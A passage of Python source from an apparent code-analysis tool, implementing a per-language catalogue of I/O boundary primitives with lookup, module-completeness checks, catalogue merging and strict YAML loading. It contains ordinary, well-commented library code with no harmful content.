        Raises:
            ValueError: if the primitive's rows disagree about ``simultaneous``.
                The flag is a property of the PRIMITIVE while its rows live in
                different YAML sections by construction — one per boundary — so
                a half-declared pair is not a typo to be resolved silently. It
                would make the marker live or inert depending on which section a
                later editor happened to update, which is the row-order defect
                this whole mechanism exists to remove. Failing loudly is the
                only reading that cannot quietly become the bug again.
        """
        rows = [p for p in self.primitives if p.qualified_name == qualified_name]
        if not rows:
            return set()
        flags = {p.simultaneous for p in rows}
        if len(flags) > 1:
            declared = sorted(p.boundary for p in rows if p.simultaneous)
            missing = sorted(p.boundary for p in rows if not p.simultaneous)
            raise ValueError(
                f"{qualified_name}: `simultaneous` is declared on "
                f"{declared} but not on {missing}. It is a property of the "
                f"primitive, so every row for it must agree — a half-declared "
                f"pair silently reintroduces the row-order dependence "
                f"it exists to remove."
            )
        if not flags.pop():
            return set()
        boundaries = {p.boundary for p in rows}
        # A SINGLE-BOUNDARY PRIMITIVE IS NEVER "SIMULTANEOUS" — there is nothing
        # for it to be simultaneous WITH. This is not defensive padding: the
        # flag is spelled per ROW, and a row legitimately groups methods that
        # differ in this respect. objc's ``net_send`` row lists the two
        # ``NSURLConnection`` request methods (genuinely both send AND receive)
        # alongside ``connectionWithRequest:delegate:``, which the ``net_recv``
        # row does not carry. Demanding surgical row splits to express that
        # would put the burden on every catalogue author and invite exactly the
        # half-declared pairs the check above rejects. Returning empty here
        # means such a method simply gets its one chain.
        if len(boundaries) < 2:
            return set()
        return boundaries

    def lookup_with_module(
        self, name: str, module_hint: str | None = None,
        *, call_construct: str | None = None,
        allow_short_name_fallback: bool = True,
        io_modes: Sequence[Optional[str]] | None = None,
        io_target_kinds: Sequence[Optional[str]] | None = None,
        argument_counts: Sequence[Optional[int]] | None = None,
    ) -> Optional[IoPrimitive]:
        """Look up a primitive with optional module context for disambiguation.

        When ``module_hint`` is provided and is not ``"external"``, filters
        short-name matches to only those whose ``module`` field is contained
        in the hint (or vice versa).  This prevents false positives like
        ``crypto/rand.Read`` matching ``net.Conn.Read``.

        Falls back to the kind-aware no-module-context gate
        (:func:`gate_named_entry`, io-boundary:F3) when:
        - ``module_hint`` is None or ``"external"`` (no module info available)
        - No filtered match is found (defensive fallback)

        ``call_construct`` (when threaded from the edge's ``meta``) lets the
        no-module gate reject untyped *method* calls outright — a bare
        ``something.replace(...)`` cannot be verified against the catalogued
        receiver type (INV-tapat/INV-maluk).

        ``io_modes`` (also threaded from the edge's ``meta``, via
        :func:`call_site_modes` so a collapsed edge contributes EVERY site's
        mode rather than the first one's — INV-vukiv) settles a
        DUAL-CLASSIFIED primitive. Without it this would return whichever row
        the catalogue happened to declare first, making every ``open(p, "w")``
        an ``fs_read`` — a false negative on real writes.

        ``io_target_kinds`` (threaded the same way, via
        :func:`call_site_target_kinds`) settles the OTHER kind of dual
        classification — the one no literal can decide, where the boundary is a
        property of the STREAM ARGUMENT. ``fgets(buf, n, stdin)`` and
        ``fgets(buf, n, f)`` are the same row and different crossings
        (WI-lipis / INV-bagok). Both seams run on every path below, because a
        predicate is inert until every call site passes it, and both abstain to
        the first-declared row so an unstamped call gets the catalogue's
        default classification.

        ``argument_counts`` (:func:`call_site_argument_counts`) drops, before
        either seam, each row that requires a count no site states
        (``IoPrimitive.requires_argument_count``).
        """
        # The arm order, the slot split and the method-on-a-disjunction
        # refusal live in :func:`named_lookup_arm`, which taint's
        # ``_lookup_named_entry`` calls too (INV-foda). What stays here is
        # this consumer's own narrowing -- the mode and target-kind seams --
        # and the short-name refusal below.
        arm, hits = named_lookup_arm(
            self._qualified_rows(name), self._short_rows(name),
            module_hint, call_construct=call_construct,
            language=self.language,
        )
        hits = _narrow_by_argument_count(hits, argument_counts)
        if arm != NAMED_ARM_GATE:
            if not hits:
                # A refusal, or nothing indexed under the name. After a
                # mismatched module this is likely NOT an IO primitive (e.g.,
                # crypto/rand.Read is not net.Conn.Read).
                return None
            # A qualified or module-filtered set can still be several rows
            # when the primitive is dual-classified, so the mode decides.
            return select_by_mode(
                _narrow_by_target_kind(hits, io_target_kinds), io_modes,
            )

        # The SHORT-NAME fallback is the only path a first-party callable can
        # reach, and the only one it can be wrong on (INV-sapit). The two paths above are safe
        # for it by construction — an exact qualified-name hit (``os.listdir``) names
        # the primitive outright, and the module filter above demands the hint agree —
        # which is why the refusal lives HERE and not at the top of the caller's loop.
        # Refusing the edge wholesale would be wrong for a RESOLVED external
        # primitive (``python:/stdlib/os.py:100-102:os.listdir:function``): a real
        # stdlib call carrying a file-path module slot and a ``function`` kind, which
        # is indistinguishable from a first-party definition by kind alone and is
        # distinguished perfectly well by the qualified name it still carries.
        if not allow_short_name_fallback:
            return None

        # No module context — kind-aware gate (io-boundary:F3): an untyped
        # method call has no receiver evidence here, so a method-kind primitive
        # must not match; a free-function call may match a function-kind hit.
        #
        # THE MODE IS NARROWED BEFORE THE GATE, NOT AFTER, as the two arms
        # above call ``select_by_mode``. C's ``fopen`` lands HERE (its dst
        # carries no module slot, so ``module_hint`` is ``external``); handed
        # to the gate unnarrowed, it would get the first-declared row and
        # ``fopen(p, "w")`` would tag ``fs_read`` however the analyzer stamped
        # ``io_mode``. A predicate is inert until every call site passes it.
        #
        # Narrowing rather than selecting, because the gate needs the whole
        # candidate LIST to apply its kind and ambiguity rules — collapsing to
        # one row first would decide what the gate exists to decide.
        return gate_named_entry(
            _narrow_by_mode(
                _narrow_by_target_kind(hits, io_target_kinds), io_modes,
            ), name, module_hint,
            self.ambiguous_names, call_construct=call_construct,
        )

    def is_stdlib_module(self, module: str) -> bool:
        """Return True when ``module`` is a recognised stdlib module.

        RECOGNITION, NOT EXAMINATION — and the distinction is load-bearing.
        This answers "does this name ship with the interpreter", which is what
        the supply-chain ecosystem classifier (``commands/supply_chain_summary.py``'s
        ``_make_ecosystem_classifier``) and the Python dependency manifest
        filter (``py_deps.py``) need. It says NOTHING about whether this
        catalogue enumerated the module's I/O: most enumerated stdlib modules
        carry no primitive row at all. A caller asking "would I have SEEN this
        module's I/O" must use :meth:`module_io_is_enumerated` instead; asking
        this one confirms "never sends data over the network" for a program
        that opens ``telnetlib.Telnet`` and writes a secret into it
        (INV-buzab).

        Match rules:
        - Exact match against :attr:`stdlib_modules` (the authoritative
          per-language interpreter list).
        - Prefix match against :attr:`stdlib_prefixes` — a prefix
          matches when ``module`` is exactly the prefix or starts with
          ``prefix + "."`` or ``prefix + "/"``. The two separators
          cover dot-namespaced languages (Python, Java) and slash-
          namespaced languages (Go's encoding/json).
        - Top-level-package fallback: a *submodule* of an enumerated
          top-level stdlib package is itself stdlib (``os.path``,
          ``unittest.mock``, ``urllib.request``). The Python catalog
          enumerates only top-level module names and declares no
          ``stdlib_prefixes``, so without this fallback every stdlib
          *submodule* import would be mis-stamped ``ecosystem=third_party``
          (WI-bifih). Keyed on the first dotted/slashed segment, so a
          third-party ``requests.sessions`` (head ``requests`` not
          enumerated) correctly stays non-stdlib.

        Returns False when both sets are empty (the default state —
        before a catalog populates them).
        """
        if not module:
            return False
        if module in self.stdlib_modules:
            return True
        for prefix in self.stdlib_prefixes:
            if module == prefix:
                return True
            for sep in (".", "/"):
                if module.startswith(prefix + sep):
                    return True
        for sep in (".", "/"):
            head = module.partition(sep)[0]
            if head != module and head in self.stdlib_modules:
                return True
        return False

    def module_io_is_enumerated(
        self, module: str, *, type_owner: str | None = None, exact: bool = False,
    ) -> bool:
        """Return True when this catalogue has ENUMERATED ``module``'s I/O surface.

        THE ONE PREDICATE ANY CONSUMER SHOULD ASK BEFORE TREATING SILENCE AS
        EVIDENCE. "No chains found in M" is an examined negative only if M's
        I/O was enumerated; otherwise it means "none I could see". Two adjacent
        predicates look like answers to that question and neither is:

        - :meth:`is_stdlib_module` answers "do I recognise this name". Asked
          here, it would let ``telnetlib``, ``ssl`` and ``ctypes`` — zero rows
          apiece — into a ``confirmed`` verdict (INV-buzab).
        - Row PRESENCE ("the catalogue declares some primitive for M") answers
          "have I catalogued ANY of M's I/O", which vouches for the rest of the
          module and for every OTHER boundary kind at once. A module can carry
          dozens of rows and still lack the one a program writes through, and
          that program would confirm "never writes to the host filesystem"
          (INV-zubuh).

        MATCHING IS EXACT. Not a prefix, not a suffix, not a component.
        Letting a declaration propagate DOWN a separator — declaring
        ``urllib`` vouching for ``urllib.request`` — on the reasoning that a
        closed-world claim about a package covers what is addressed through its
        name, is wrong in at least three shipped languages:

        - ``urllib`` is a NAMESPACE package. ``urllib.request`` (opens URLs),
          ``urllib.parse`` (pure string work) and ``urllib.error`` are
          independent modules with unrelated I/O surfaces. Auditing one says
          nothing about the others, so propagation would promote an unaudited
          network module on the strength of a string.
        - In Go the separator is not containment at all. ``crypto/tls``,
          ``os/exec`` and ``math/rand`` are independent packages; a declaration
          for ``math`` would vouch for ``math/rand``, and one for ``os``
          for ``os/exec`` — the subprocess surface.
        - Rust and C++ namespace with ``::``, so a dot/slash propagation rule
          would be too loose for Go and inert for Rust at once. A rule that is
          wrong in one direction for one language and absent for another is
          not one rule.

        So an auditor declares every module they actually audited, submodules
        included, and the predicate never infers a second module from a first.
        That is more authoring per unit of confirmability and it is the only
        version that means what it says.

        NOR IS IT A SUFFIX, which is the other half of the safety argument.
        :func:`_module_matches` — the boundary TAGGER's rule — matches trailing
        components when the catalogue row is the longer side, so a bare
        ``unix`` slot finds the ``golang.org/x/sys/unix`` row (a slot with MORE
        leading components than the row is a different owner, WI-mujod). The two stay separate on purpose: the tagger is permissive
        because a missed tag loses a finding, while this gate is strict because
        a wrong permit manufactures a false all-clear. Unifying them toward the
        tagger would make a cosmetic module-string respell a security-relevant
        edit.

        An empty ``module_completeness`` therefore means "nothing has
        been enumerated", and every module blocks. That is the correct starting
        state for a catalogue nobody has audited, and it is the state MOST
        shipped catalogues are in (ask the catalogues for the current count;
        a hardcoded one decays).

        BOTH CONSUMERS OF THE CLOSED-WORLD CLAIM COME THROUGH HERE — the
        verify-claims coverage gate and the F3 Filter 2 ``external_potential``
        skip — because they ask one question ("is an unmatched call into this
        module provably not I/O") and a second home for it would drift.

        A TYPE IS NOT A CHILD MODULE (ADR-0016 §7, owner ruling 2026-11-04).
        A grant is an audit of one module's source, and the types that module
        defines live in that source, so a grant on ``P`` also vouches for a
        slot naming a type defined at ``P`` (``io.TextIOWrapper`` under
        ``io``). Never for a child module: the counterexamples above all
        still bind. Whether the part after ``P`` is a type is never guessed
        from spelling where spelling does not settle it; it is answered by
        :meth:`type_owner_of`, from the slot's producer (*type_owner*, the
        edge's ``slot_type_owner`` stamp) or the language's own spelling, and
        otherwise the slot is matched exactly. The owner's grant must also say
        its types were read (``module_types_read``): a grant made before the
        ruling audited the module's functions, and its types only once it is
        re-read. ``exact`` asks only whether ``module`` itself is granted.
        """
        if not module:
            return False
        if module in self.module_completeness:
            return True
        if exact:
            return False
        owner = self.type_owner_of(module, type_owner)
        return (
            owner is not None and owner in self.module_completeness
            and owner in self.module_types_read
        )

    def vouching_grant(self, module: str, *, type_owner: str | None = None) -> str | None:
        """The grant that makes ``module`` an examined negative, or None:
        ``module`` itself when granted, else the owner of the type it names
        (:meth:`module_io_is_enumerated`, the one reader of the grants)."""
        if not self.module_io_is_enumerated(module, type_owner=type_owner):
            return None
        if self.module_io_is_enumerated(module, exact=True):
            return module
        return self.type_owner_of(module, type_owner)

    def type_owner_of(self, module: str, stamped: str | None = None) -> str | None:
        """The owner path ``module`` names a type defined at, when that is
        known (ADR-0016 §7's oracles, in order), else None.

        (1) *stamped*, the producer's statement, counts only when ``module``
        is that owner followed by a member separator and a name: a stamp is
        a fact about this slot, and a stamp that does not prefix it is not.
        (2) Go's spelling: a child package is joined with ``/`` and a member
        with ``.``, and only an exported (capitalised) name can be called on
        from another package, so ``os.File`` is a type at ``os`` and
        ``os/exec`` and ``gopkg.in/yaml.v3`` are packages. (3) A language's
        module enumeration is not consulted yet (Python lists top-level
        modules only). (4) Otherwise None: exact match only.
        """
        if stamped:
            rest = module[len(stamped):] if module.startswith(stamped) else ""
            sep = next((p for p in MEMBER_NAME_SEPARATORS if rest.startswith(p)), "")
            if sep and rest[len(sep):] and "/" not in rest:
                return stamped
            return None
        if self.language == "go":
            head, dot, tail = module.rpartition(".")
            if dot and head and "/" not in tail and tail[:1].isupper():
                return head
        return None

    def declares_opaque_crossing(self, module: str, name: str) -> bool:
        """Does ANY row for this primitive carry an opaque boundary (INV-gahuz)?

        ASKED OVER EVERY ROW, NOT OVER THE ONE ``classify_call`` RETURNED, and
        that distinction is the whole reason this method exists rather than a
        ``primitive.boundary in OPAQUE_BOUNDARIES`` test at the call site.
        ``lookup_with_module`` returns a SINGLE primitive, so a call catalogued
        under two boundaries is reported under whichever row is found first —
        and opacity can lose that race. Two shipped primitives are masked
        exactly this way, both in Scala:

            scala.sys.process.Process.apply  -> returned as fs_write
            scala.sys.process.Process.run    -> returned as fs_write

        Their own catalogue note says why the second row exists — *"Scala
        process execution (can write to filesystem via shell commands)"* — so
        the author correctly recorded that a launch may also write, and that
        row is the one a first-match lookup returns. A boundary-blind ``examined`` shortcut
        reading only the first match would treat both as a known filesystem
        surface and permit a clean network verdict over a process launch.

        The rule is one-way on purpose: a primitive is opaque if ANY of its
        rows says so. Opacity is a property of what the call DOES (control
        leaves the process), and a second row naming an additional boundary
        adds information about that same call rather than retracting it.
        """
        return any(
            primitive.boundary in OPAQUE_BOUNDARIES
            and primitive.module == module
            and primitive.name == name
            for primitive in self.primitives
        )

    def deferred_crossings(self, module: str, name: str) -> frozenset[str]:
        """Which DATA boundaries this primitive's rows put in shadow (ADR-0049).

        The deferred-crossing sibling of :meth:`declares_opaque_crossing`, and
        asked the same way for the same reason: OVER EVERY ROW, never
        over the one ``classify_call`` returned. ``classify_call`` yields ONE
        primitive, so a call catalogued under two boundaries answers with
        whichever row wins, and a boundary-blind check would miss a deferred
        crossing whose *other* row happened to be found first.

        Returns the SHADOWED boundaries (``net_recv``), not the declared ones
        (``net_listen``), because the shadow is what every caller actually
        wants to ask about — "may I confirm a clean ``net_recv`` verdict here".
        Returning the declared tag would push the
        :data:`DEFERRED_CROSSING_SHADOWS` lookup out to each caller -- a
        second home for one fact, free to drift.

        A frozenset rather than a single value: nothing stops a future
        primitive from deferring two boundaries at once, and a scalar return
        would silently pick one, as a boundary-blind opacity check does.
        """
        return frozenset(
            DEFERRED_CROSSING_SHADOWS[primitive.boundary]
            for primitive in self.primitives
            if primitive.boundary in DEFERRED_CROSSING_SHADOWS
            and primitive.module == module
            and primitive.name == name
        )

    def merge(self, parent: IoBoundaryCatalog) -> IoBoundaryCatalog:
        """Merge a parent catalog into this one. Self's entries take precedence.

        Used for language inheritance (e.g. Scala inherits from Java):
        Scala-specific entries override Java entries with the same qualified
        name, while Java entries not present in Scala are added.

        ``stdlib_other`` is unioned across child and parent so a Kotlin
        project benefits from Java's enumerated stdlib non-IO symbols.
        ``status`` and ``stdlib_provenance`` stay on the child — the
        completeness claim belongs to the language whose catalog is
        being loaded, not the parent.

        ``stdlib_modules``, ``stdlib_prefixes`` and
        ``module_completeness`` are also unioned across child
        and parent. Child entries win for ``module_completeness``
        on key collision (the child language is what was loaded).
        """
        existing_qnames = {p.qualified_name for p in self.primitives}
        merged_primitives = list(self.primitives) + [
            p for p in parent.primitives
            if p.qualified_name not in existing_qnames
        ]
        merged_ambiguous = self.ambiguous_names | parent.ambiguous_names
        merged_stdlib_other = self.stdlib_other | parent.stdlib_other
        merged_stdlib_modules = self.stdlib_modules | parent.stdlib_modules
        # Dedupe prefixes while preserving child-first order.
        merged_prefix_list = list(self.stdlib_prefixes) + [
            p for p in parent.stdlib_prefixes
            if p not in self.stdlib_prefixes
        ]
        merged_completeness: dict[str, str] = dict(parent.module_completeness)
        merged_completeness.update(self.module_completeness)
        merged_types_read: dict[str, str] = dict(parent.module_types_read)
        merged_types_read.update(self.module_types_read)
        return IoBoundaryCatalog(
            language=self.language,
            primitives=merged_primitives,
            ambiguous_names=merged_ambiguous,
            status=self.status,
            stdlib_provenance=self.stdlib_provenance,
            stdlib_other=merged_stdlib_other,
            stdlib_modules=merged_stdlib_modules,
            stdlib_prefixes=tuple(merged_prefix_list),
            module_completeness=merged_completeness,
            module_types_read=merged_types_read,
        )

    @classmethod
    def from_yaml(cls, path: Path) -> IoBoundaryCatalog:
        """Load a catalog from a YAML file."""
        content = path.read_text(encoding="utf-8")
        # Strict, so a duplicated key is refused rather than silently
        # resolved to its last occurrence (INV-nular).
        data = load_yaml_strict(content, origin=str(path)) or {}
        refuse_unknown_provenance(data, path, what="I/O catalogue")
        return cls._from_dict(data)

    @classmethod
    def _from_dict(cls, data: dict[str, Any]) -> IoBoundaryCatalog:
        """Build a catalog from a parsed YAML dict.

        Validates ``status`` + ``stdlib_provenance`` and
        parses the ``stdlib_other`` section. Hard-errors at load
        time on missing/invalid provenance for ``status:
        provenance_declared`` catalogs (see :func:`_validate_catalog_dict`).
        """
        language = data.get("language", "unknown")
        # A key nothing reads is refused, at every level the loader reads
        # (WI-hapon). Otherwise an overlay with ``net_sendd:`` or a row key
        # ``function:`` would load ZERO rows with no message, and its author
        # would believe in rows that classify nothing.
        reject_unknown_keys(
            data, _CATALOGUE_KEYS, origin=f"I/O catalogue for {language!r}",
            where="top-level", error=ValueError, reasons=_UNREAD_KEY_REASONS,
        )
        status = data.get("status", "provenance_declared")
        provenance = data.get("stdlib_provenance")
        if provenance is not None and not isinstance(provenance, dict):
            raise ValueError(
                f"Catalog for {language!r} stdlib_provenance must be a "
                f"mapping, got {type(provenance).__name__}.",
            )
        _validate_catalog_dict(language, status, provenance)
        primitives: list[IoPrimitive] = []

        # Closed set of catalog-declarable boundary tags (single-sourced at
        # module level so verify_claims can validate against the same
        # vocabulary; see CATALOG_BOUNDARY_TYPES / KNOWN_IO_BOUNDARIES).
        for boundary in CATALOG_BOUNDARY_TYPES:
            # A section or row of the wrong type is refused, not skipped: a
            # skipped ``net_send: 5`` in an overlay would read as "no net_send
            # rows", a clean answer the file never gave.
            entries = data.get(boundary) or []
            if not isinstance(entries, list):
                raise ValueError(
                    f"{language}: '{boundary}:' must be a list of rows, got "
                    f"{type(entries).__name__}."
                )
            for entry in entries:
                if not isinstance(entry, dict):
                    raise ValueError(
                        f"{language}: each '{boundary}:' row must be a "
                        f"mapping, got {type(entry).__name__}."
                    )
                reject_unknown_keys(
                    entry, _ROW_KEYS, origin=f"I/O catalogue for {language!r}",
                    where=f"'{boundary}:' row", error=ValueError,
                )
                module = entry.get("module", "")
                notes = entry.get("notes", "")
                # ``simultaneous`` is row-level rather than catalogue-level so
                # it sits beside the rows it qualifies; the cross-section
                # agreement check lives in ``simultaneous_boundaries_for``
                # (INV-zumin).
                simultaneous = bool(entry.get("simultaneous", False))
                # ``boundary_ruling``: same row-level placement and same
                # rows-must-agree discipline as ``simultaneous`` above; the
                # cross-section check lives in ``multi_boundary_reason``
                # (INV-vaduk).
                boundary_ruling = entry.get("boundary_ruling")
                if boundary_ruling is not None:
                    boundary_ruling = str(boundary_ruling)
                    if boundary_ruling not in VALID_BOUNDARY_RULINGS:
                        raise ValueError(
                            f"{language}: {module}.{entry.get('functions') or entry.get('methods')}"
                            f" declares boundary_ruling={boundary_ruling!r}; "
                            f"expected one of {sorted(VALID_BOUNDARY_RULINGS)}. "
                            f"An unrecognised value would be dropped by the "
                            f"row reader and the row would read as ruled "
                            f"while resolving to nothing."
                        )

                # ``abstains_to`` is row-level for the same reason
                # ``simultaneous`` and ``boundary_ruling`` are: it sits beside
                # the rows it qualifies. The cross-row agreement check runs
                # after the loop, once every section has been read (INV-fatok).
                abstains_to = entry.get("abstains_to")
                if abstains_to is not None:
                    abstains_to = str(abstains_to)
                    if abstains_to not in CATALOG_BOUNDARY_TYPES:
                        raise ValueError(
                            f"{language}: {module}."
                            f"{entry.get('functions') or entry.get('methods')}"
                            f" declares abstains_to={abstains_to!r}, which is "
                            f"not a catalogue boundary; expected one of "
                            f"{sorted(CATALOG_BOUNDARY_TYPES)}. An "
                            f"unrecognised value would be dropped by the row "
                            f"reader and the row would read as having chosen "
                            f"a fallback while the registry order decided it."
                        )
                # ``requires_target_kind``: row-level, validated at load
                # (WI-dorus). A kind the analyzers never stamp, or one that maps to a DIFFERENT boundary in this
                # row's direction, would make a row that can never match read
                # as a sink or source that exists.
                requires_target_kind = entry.get("requires_target_kind")
                if requires_target_kind is not None:
                    requires_target_kind = str(requires_target_kind)
                    _check_required_target_kind(
                        language, module, boundary, requires_target_kind,
                    )
                # ``requires_argument_count``: row-level. Anything but a
                # non-negative integer could never equal a stated count, and
                # the row would read as a primitive that exists.
                requires_argument_count = _required_argument_counts(
                    language, module, boundary, entry.get("requires_argument_count"),
                )
                # ``resource_naming`` is row-level for the same reason
                # ``boundary_ruling`` and ``abstains_to`` are, and validated at
                # load for the same reason too: every failure mode is silent,
                # and in this field a silent one means the SUPPRESSION GATE
                # deciding differently from what the catalogue appears to say
                # (WI-bulag).
                _row_names = list(entry.get("functions") or []) + list(
                    entry.get("methods") or []
                )
                _naming = _validate_resource_naming(
                    language, module, _row_names, entry.get("resource_naming")
                )
                returns_handle = _validate_returns_handle(
                    language, module, boundary, _row_names,
                    entry.get("returns_handle", False),
                )

                # One loop over the registered sections, each kind from the
                # registry, so a newly registered section loads without a
                # loader edit (WI-mifup).
                # Naming is a CALL's: an attribute is read, not called.
                for section in YAML_SECTIONS:
                    kind = kind_for_yaml_section(section)
                    for name in entry.get(section, []):
                        resource_args, content_args, danger = (
                            (None, None, False) if read_not_called(kind)
                            else _naming.get(name, (None, None, False))
                        )
                        primitives.append(IoPrimitive(
                            boundary=boundary,
                            module=module,
                            name=name,
                            kind=kind,
                            notes=notes,
                            simultaneous=simultaneous,
                            boundary_ruling=boundary_ruling,
                            abstains_to=abstains_to,
                            requires_target_kind=requires_target_kind,
                            requires_argument_count=requires_argument_count,
                            returns_handle=returns_handle,
                            resource_naming_args=resource_args,
                            content_args=content_args,
                            resource_is_danger=danger,
                        ))

        primitives = _apply_abstention_targets(language, primitives)
        # A primitive gated in BOTH directions is refused here, at load
        # (WI-suhug), so the ValueError names the catalogue rather than surfacing
        # from inside a match on some repository.
        _target_kind_gated_directions(primitives)

        ambiguous = frozenset(data.get("ambiguous_names", []))

        # Parse stdlib_other (non-IO stdlib symbols).
        stdlib_other_set: set[str] = set()
        stdlib_other_entries = data.get("stdlib_other", [])
        if isinstance(stdlib_other_entries, list):
            for entry in stdlib_other_entries:
                if not isinstance(entry, dict):
                    continue
                reject_unknown_keys(
                    entry, _STDLIB_OTHER_ROW_KEYS,
                    origin=f"I/O catalogue for {language!r}",
                    where="'stdlib_other:' row", error=ValueError,
                )
                module = entry.get("module", "")
                for kind_key in ("functions", "methods", "attributes"):
                    for sym_name in entry.get(kind_key, []):
                        stdlib_other_set.add(f"{module}.{sym_name}")

        # Parse stdlib_modules (authoritative interpreter list).
        # Two YAML shapes are accepted: a flat list of strings ("os") and
        # a list of dicts with a ``module`` key plus an optional
        # ``completeness:`` flag and ``retrieved:`` date for the closed-
        # world gating of Filter 2.
        stdlib_modules_set: set[str] = set()
        completeness_map: dict[str, str] = {}
        types_read_map: dict[str, str] = {}
        stdlib_modules_raw = data.get("stdlib_modules", [])
        if isinstance(stdlib_modules_raw, list):
            for entry in stdlib_modules_raw:
                if isinstance(entry, str):
                    stdlib_modules_set.add(entry)
                elif isinstance(entry, dict):
                    name = entry.get("module")
                    if not isinstance(name, str) or not name:
                        continue
                    stdlib_modules_set.add(name)
                    if entry.get("completeness") == "complete":
                        retrieved = entry.get("retrieved")
                        if not isinstance(retrieved, str) or not retrieved:
                            raise ValueError(
                                f"Catalog for {language!r} stdlib_modules "
                                f"entry {name!r} declares completeness: "
                                f"complete but is missing a "
                                f"``retrieved:`` ISO date. Closed-world "
                                f"reasoning requires provenance.",
                            )
                        completeness_map[name] = retrieved

        # Parse stdlib_prefixes (hierarchical-namespace languages).
        stdlib_prefixes_list: list[str] = []
        prefixes_raw = data.get("stdlib_prefixes", [])
        if isinstance(prefixes_raw, list):
            for entry in prefixes_raw:
                if isinstance(entry, str) and entry:
                    stdlib_prefixes_list.append(entry)

        # Parse stdlib_module_completeness as an optional
        # top-level section, separate from stdlib_modules. This shape
        # keeps the operator script (which regenerates stdlib_modules
        # from the live interpreter) decoupled from the hand-curated
        # closed-world flags — the script never has to merge dict-form
        # entries it didn't author.
        # TWO SPELLINGS, ONE MEANING. ``module_completeness`` is canonical;
        # the legacy ``stdlib_module_completeness`` is still read HERE — the
        # shipped-catalogue loader — so curated YAML using it keeps loading
        # rather than silently losing its completeness entries.
        # :func:`load_overlay_catalog` deliberately does NOT accept the legacy
        # spelling: in an overlay it would be a claim about a stdlib the
        # overlay is not describing.
        completeness_section = data.get(
            "module_completeness",
            data.get("stdlib_module_completeness", []),
        )
        if isinstance(completeness_section, list):
            for entry in completeness_section:
                if not isinstance(entry, dict):
                    continue
                reject_unknown_keys(
                    entry, _COMPLETENESS_ROW_KEYS,
                    origin=f"I/O catalogue for {language!r}",
                    where="'module_completeness:' entry", error=ValueError,
                )
                name = entry.get("module")
                if not isinstance(name, str) or not name:
                    continue
                # NO AUTO-PROMOTE INTO ``stdlib_modules``. "I enumerated this
                # module's I/O" (an audit result) and "this name ships with
                # the interpreter" (provenance, feeding the supply-chain
                # ecosystem classifier and py_deps) are different facts.
                # ADR-0016 forbids conflating them for overlays — "a
                # ``requests`` overlay must not relabel a PyPI package as
                # stdlib; that feeds the dependency classifier and the F3
                # filter, and would be a supply-chain misread rather than an
                # I/O one" — and :func:`load_overlay_catalog` enforces it by
                # popping ``stdlib_modules``. Promoting here would defeat that
                # pop: an overlay's completeness entry for ``requests`` would
                # make ``is_stdlib_module("requests")`` return True on the
                # merged catalogue.
                if entry.get("completeness") == "complete":
                    retrieved = entry.get("retrieved")
                    if not isinstance(retrieved, str) or not retrieved:
                        raise ValueError(
                            f"Catalog for {language!r} "
                            f"module_completeness entry {name!r} "
                            f"declares completeness: complete but is "
                            f"missing a ``retrieved:`` ISO date. "
                            f"Closed-world reasoning requires provenance.",
                        )
                    completeness_map[name] = retrieved
                    types_read = entry.get("types_read")
                    if types_read is not None:
                        if not isinstance(types_read, str) or not types_read:
                            raise ValueError(
                                f"Catalog for {language!r} module_completeness "
                                f"entry {name!r}: ``types_read:`` must be the "
                                f"ISO date its types were read.",
                            )
                        types_read_map[name] = types_read

        catalog = cls(
            language=language,
            primitives=primitives,
            ambiguous_names=ambiguous,
            status=status,
            stdlib_provenance=provenance,
            stdlib_other=frozenset(stdlib_other_set),
            stdlib_modules=frozenset(stdlib_modules_set),
            stdlib_prefixes=tuple(stdlib_prefixes_list),
            module_completeness=completeness_map,
            module_types_read=types_read_map,
        )
        return catalog


# ---------------------------------------------------------------------------
# Catalog loading
# ---------------------------------------------------------------------------

_CATALOG_DIR = Path(__file__).parent / "io_primitives"

#: The LEGACY ``status`` spelling an overlay may still carry (WI-sihiz).
#: ``status`` is a shipped catalogue's completeness claim —
#: ``provenance_declared`` cites the language's stdlib source,
#: ``in_progress`` admits it is partial — and an overlay makes neither: it
#: describes third-party surface hypergumbo does not own (ADR-0016 §27). So an
#: overlay omits the key. ``overlay`` is still accepted because copies that
#: ``init-catalogs`` seeded into users' io_primitives.d may carry it. Where a
#: file came from is ``provenance:`` (ADR-0061), not ``status``.
_LEGACY_OVERLAY_STATUS = "overlay"

# Languages that share an IO primitive catalog and have none of their own.
# TypeScript shares the JavaScript catalog. (C++ has its own catalog and
# inherits C's through ``_CATALOG_PARENTS`` below.)
_CATALOG_ALIASES: dict[str, str] = {
    "typescript": "javascript",
    # JVM languages that lack their own catalog share the Java IO catalog
    "groovy": "java",
}

# Languages with their own catalog that also inherit from a parent.
# The child catalog takes precedence; parent entries fill in the gaps.
# Kotlin needs this rather than a plain alias so kotlin.yaml can add
# Kotlin-specific stdlib / ktor / Android entries that have no Java
# analog (WI-rujos).
_CATALOG_PARENTS: dict[str, str] = {
    "scala": "java",
    "kotlin": "java",
    # Elixir inherits Erlang stdlib — `:gen_tcp.send` / `:file.read` /
    # `:ets.lookup` all call the Erlang modules directly (WI-vibur).
    "elixir": "erlang",
    # C++ inherits the C catalog (libc, POSIX) and the cpp.yaml child
    # adds the iostream surface (``std::cout`` / ``cerr`` / ``cin``).
    # A parent rather than an alias (WI-zojid): the alias form would require
    # the C++-only ``module: std`` entries to live in c.yaml, polluting the
    # C-only catalog.
    "cpp": "c",
}


def _catalog_path_for(language: str) -> Optional[Path]:
    """The shipped catalogue file for ``language``, or ``None`` if there is none.

    ONE RULE FOR TWO CALLERS (INV-lufib). :func:`load_catalog` resolves a
    language to a file directly-then-by-alias, and the overlay loop asks the
    same question — "is this a language hypergumbo has a catalogue for?" — to
    tell an overlay meant for ANOTHER language (skip) from one naming a
    language that does not exist (``language: pyton``, refuse). Re-deriving
    that inline would put the alias table's behaviour in two places, and
    ``typescript`` resolving through ``_CATALOG_ALIASES`` rather than a file of
    its own is exactly the case a second copy gets wrong.
    """
    path = _CATALOG_DIR / f"{language}.yaml"
    if path.exists():
        return path
    alias = _CATALOG_ALIASES.get(language)
    if alias:
        alias_path = _CATALOG_DIR / f"{alias}.yaml"
        if alias_path.exists():
            return alias_path
    return None


def shipped_catalog_paths(language: str) -> "list[Path]":
    """The shipped built-in files :func:`load_catalog` reads for ``language``.

    Its own catalogue (directly or by alias) and, where the language inherits
    one, its parent's -- the same resolution ``load_catalog`` performs, so a
    verdict naming the files it rested on (ADR-0061 ruling 5) names these.
    """
    path = _catalog_path_for(language)
    if path is None:
        return []
    paths = [path]
    parent = _CATALOG_PARENTS.get(language)
    if parent and (_CATALOG_DIR / f"{parent}.yaml").exists():
        paths.append(_CATALOG_DIR / f"{parent}.yaml")
